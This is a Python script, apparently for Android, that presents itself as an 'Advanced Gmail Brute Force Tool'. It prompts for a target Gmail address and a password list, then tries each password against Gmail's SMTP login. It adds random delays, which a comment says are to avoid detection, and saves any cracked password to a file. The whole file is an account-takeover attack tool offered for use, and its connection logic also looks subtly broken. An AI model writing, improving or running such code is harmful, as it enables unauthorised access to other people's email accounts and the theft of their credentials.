import smtplib
import os
import time
import random
from android.storage import app_storage_path
import socket
import ssl

class GmailBruteForcer:
    def __init__(self):
        self.user_agents = [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
            "Mozilla/5.0 (Linux; Android 10; SM-G975F)",
            "Mozilla/5.0 (iPhone; CPU iPhone OS 13_3 like Mac OS X)"
        ]
        self.timeout = 15
        self.delay_range = (1, 5)
        self.max_attempts = 50
        self.attempt_count = 0
        
    def colored(self, text, color):
        colors = {
            'green': '\033[92m',
            'red': '\033[91m',
            'yellow': '\033[93m',
            'blue': '\033[94m',
            'end': '\033[0m'
        }
        return f"{colors.get(color, '')}{text}{colors['end']}"
    
    def get_smtp_connection(self):
        try:
            context = ssl.create_default_context()
            sock = socket.create_connection(('smtp.gmail.com', 587))
            server = smtplib.SMTP(timeout=self.timeout)
            server.set_debuglevel(0)
            server.starttls(context=context)
            server.connect('smtp.gmail.com', 587)
            server.ehlo()
            return server
        except Exception as e:
            print(self.colored(f"[!] Connection Error: {str(e)}", 'red'))
            return None
    
    def load_passwords(self, file_path):
        if not os.path.exists(file_path):
            print(self.colored(f"[!] File not found: {file_path}", 'red'))
            return None
        
        try:
            with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
                passwords = [p.strip() for p in f.readlines() if p.strip()]
                return passwords
        except Exception as e:
            print(self.colored(f"[!] Error reading file: {str(e)}", 'red'))
            return None
    
    def check_email(self, email):
        if not email or '@' not in email or 'gmail.com' not in email:
            return False
        return True
    
    def run_attack(self):
        print(self.colored("\n[+] Advanced Gmail Brute Force Tool", 'blue'))
        print(self.colored("="*40, 'yellow'))
        
        user = input("[?] Enter target email: ").strip()
        if not self.check_email(user):
            print(self.colored("[!] Invalid Gmail address", 'red'))
            return
        
        storage_path = app_storage_path()
        print(f"\n[+] Storage path: {storage_path}")
        print("[+] Place your password file in this directory\n")
        
        password_file = input("[?] Enter password file name: ").strip()
        file_path = os.path.join(storage_path, password_file)
        
        passwords = self.load_passwords(file_path)
        if not passwords:
            return
        
        print(self.colored(f"\n[+] Loaded {len(passwords)} passwords", 'green'))
        print(self.colored("[+] Starting attack...\n", 'yellow'))
        
        server = self.get_smtp_connection()
        if not server:
            return
        
        try:
            for idx, password in enumerate(passwords, 1):
                if self.attempt_count >= self.max_attempts:
                    print(self.colored("\n[!] Max attempts reached (50)", 'red'))
                    break
                
                try:
                    server.login(user, password)
                    print(self.colored(
                        f"\n[+] SUCCESS! Password found: {password}", 
                        'green'))
                    with open('success.txt', 'w') as f:
                        f.write(f"Email: {user}\nPassword: {password}")
                    break
                except smtplib.SMTPAuthenticationError:
                    print(self.colored(
                        f"[{idx}/{len(passwords)}] Failed: {password}", 
                        'red'))
                except Exception as e:
                    print(self.colored(
                        f"[!] Error: {str(e)} - Retrying...", 
                        'yellow'))
                    server = self.get_smtp_connection()
                    if not server:
                        break
                    continue
                
                self.attempt_count += 1
                
                # تأخير عشوائي لتجنب الكشف
                delay = random.uniform(*self.delay_range)
                time.sleep(delay)
                
        finally:
            try:
                server.quit()
            except:
                pass

if __name__ == "__main__":
    tool = GmailBruteForcer()
    tool.run_attack()